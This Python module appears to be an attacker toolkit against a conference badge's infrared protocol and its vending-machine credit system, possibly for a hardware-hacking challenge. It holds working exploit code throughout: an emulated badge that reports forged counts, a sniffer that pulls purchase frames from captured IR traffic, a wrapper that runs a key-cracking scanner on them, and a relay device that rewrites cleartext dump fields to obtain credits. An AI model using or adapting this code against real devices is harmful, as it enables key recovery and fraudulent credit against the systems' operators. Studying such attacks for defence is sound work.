"""Attacker-side building blocks. None of this is firmware: it is what someone with an IR
bridge (HackIR, Flipper, another micro) can do. Everything speaks raw frames so the same
objects can be driven by the emulator or by a real serial/IR transport.
"""
import os
import random
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

from proto import frame, speck  # noqa: E402
from proto.dump import Dump, FLAG_CON_START, spend_confirm_plain  # noqa: E402

ORACLE_SCAN = os.path.join(ROOT, "cracker", "oracle_scan")
GPU_SCAN = os.path.join(ROOT, "cracker", "gpu_scan")


def farm_frames(skip=()):
    """One social ping from every id 0x000..0x2FF: fills a badge's seen-bitmap."""
    return [frame.Frame(frame.STATUS_CON_START, frame.T_PING, i).encode()
            for i in range(0x300) if i not in skip]


def bitmap_with(n):
    """A 96-byte bitmap with the first n bits set."""
    b = bytearray(96)
    for i in range(n):
        b[i >> 3] |= 1 << (i & 7)
    return bytes(b)


class EmulatedBadge:
    """A device that sits in the vendo socket and *is* the badge as far as the server can tell.

    It needs the key of the id it claims only to answer the type-3 handshake. The dump is
    cleartext, so counts, spent and flags are whatever we say they are.
    """

    def __init__(self, badge_id, key=None, cnt=768, spent=0, flags=FLAG_CON_START, rng=None):
        self.id, self.key = badge_id, (bytes(key) if key else None)
        self.cnt, self.spent, self.flags = cnt, spent, flags
        self.once = 0
        self.rng = rng or random.Random(0xC0FFEE)
        self.requests = []          # decrypted type-3 blocks seen
        self.after_spend = None     # optional hook(self, want) replacing the default bookkeeping
        self.after_reply = None     # optional hook(self) run once the type-4 has been built
        self.silent = False

    def _f(self, t, data):
        return frame.Frame(frame.STATUS_CON_START, t, self.id, data).encode()

    def on_ir(self, raw):
        try:
            f = frame.decode(raw)
        except ValueError:
            return []
        if f.badge_id != frame.VENDO_ID or self.silent:
            return []
        if f.type == frame.T_DUMP_REQ:
            self.once = self.rng.randrange(1, 0x10000)
            d = Dump(flags=self.flags, spent=self.spent & 0xFFFF, bitmap=bitmap_with(self.cnt),
                     food=255, state=0x0200, once=self.once)
            return [self._f(frame.T_DUMP, d.encode())]
        if f.type == frame.T_SPEND and self.key:
            p = speck.decrypt(self.key, f.data)
            self.requests.append(p)
            if sum(p) & 0xFF or p[0] != self.id >> 8 or p[1] != self.id & 0xFF:
                return []           # wrong key for this id: stay quiet like a real badge
            want = (p[4] << 8) | p[5]
            if self.after_spend:
                self.after_spend(self, want)
            else:
                self.spent += want
            n = self.once ^ 0x5A5A  # anything whose two bytes both differ from the old once
            plain = spend_confirm_plain(self.id, p[6:9], want, n)
            reply = [self._f(frame.T_CONFIRM, speck.encrypt(self.key, plain))]
            if self.after_reply:
                self.after_reply(self)
            return reply
        return []


def sniff_transaction(ir_log):
    """From a list of (direction, raw) pull the last complete purchase: dump -> type 3 -> type 4.

    Uses only what is visible on the air. Every badge in view answers a dump request, so the dump is matched
    to the purchase by the cleartext sender id of the type-4 reply, not by position alone: the once that the
    type-3 carries is the one in that badge's last dump before the type-3.
    """
    frames = [frame.decode(raw) for _, raw in ir_log]
    raws = [raw for _, raw in ir_log]
    for i in range(len(frames) - 1, -1, -1):
        if frames[i].type != frame.T_CONFIRM:
            continue
        bid = frames[i].badge_id
        t3 = next((j for j in range(i - 1, -1, -1) if frames[j].type == frame.T_SPEND), None)
        if t3 is None:
            continue
        d = next((j for j in range(t3 - 1, -1, -1) if frames[j].type == frame.T_DUMP and frames[j].badge_id == bid), None)
        if d is None:
            continue
        return {"badge_id": bid, "once": Dump.decode(frames[d].data).once, "type3": raws[t3], "type4": raws[i]}
    raise ValueError("no complete transaction in capture")


def crack(tx, start=0, end=0xFFFFFFFF, credits=None, keys_per_seed=104, threads=None, gpu=False):
    """Run the CPU (or Metal GPU) scanner on a sniffed transaction. Returns (key bytes, seed32, key_index, raw output)."""
    cmd = [GPU_SCAN if gpu else ORACLE_SCAN, "--type3", tx["type3"].hex(), "--type4", tx["type4"].hex(),
           "--badge-id", "0x%04x" % tx["badge_id"], "--dump-once", "%04x" % tx["once"],
           "--start", str(start), "--end", str(end), "--keys-per-seed", str(keys_per_seed), "--quiet"]
    if credits:
        cmd += ["--credits", ",".join(str(c) for c in credits)]
    if threads and not gpu:
        cmd += ["--threads", str(threads)]
    p = subprocess.run(cmd, capture_output=True, text=True)
    for line in p.stdout.splitlines():
        if line.startswith("MATCH"):
            kv = dict(tok.split("=", 1) for tok in line.split()[1:] if "=" in tok)
            return bytes.fromhex(kv["key"]), int(kv["seed32"]), int(kv["key_index"]), p.stdout + p.stderr
    return None, None, None, p.stdout + p.stderr


class RelayDevice:
    """A keyless device for the vending socket that relays to a real badge held elsewhere.

    It cannot read or forge the encrypted type-3/type-4 blocks, so it forwards them untouched and lets the real
    badge do the cryptography. The dump is cleartext, so it rewrites the two numbers the server computes credits
    from and leaves the id and the once alone (the once must stay real: the badge checks it).

    The operator knows what was typed on the keypad, so `request` (the 16-bit amount the server will ask for) is
    set by hand: 0x1000 for the Red Badge at either price. Plans are the same three as proto.evil.EvilBadge.
    """

    PLANS = ("plain", "red-65536", "wrap")

    def __init__(self, badge, plan=0, request=0x1000):
        self.badge, self.request = badge, request
        self.id = badge.id
        self.set_plan(plan)

    def set_plan(self, plan):
        self.plan = plan % len(self.PLANS)
        self.seen, self.spent = (0, 1) if self.PLANS[self.plan] == "wrap" else (768, 0)

    def on_ir(self, raw):
        f = frame.decode(raw)
        replies = self.badge.on_ir(raw) or []
        out = []
        for r in replies:
            g = frame.decode(r)
            if g.type == frame.T_DUMP:
                d = Dump.decode(g.data)
                d.bitmap, d.spent = bitmap_with(self.seen), self.spent & 0xFFFF
                r = frame.Frame(g.status, g.type, g.badge_id, d.encode()).encode()
            elif g.type == frame.T_CONFIRM and f.type == frame.T_SPEND:
                if self.PLANS[self.plan] == "red-65536" and self.request == 0x1000:
                    self.seen, self.spent = 767, 0xFFFF
                else:
                    self.spent = (self.spent + self.request) & 0xFFFF
            out.append(r)
        return out
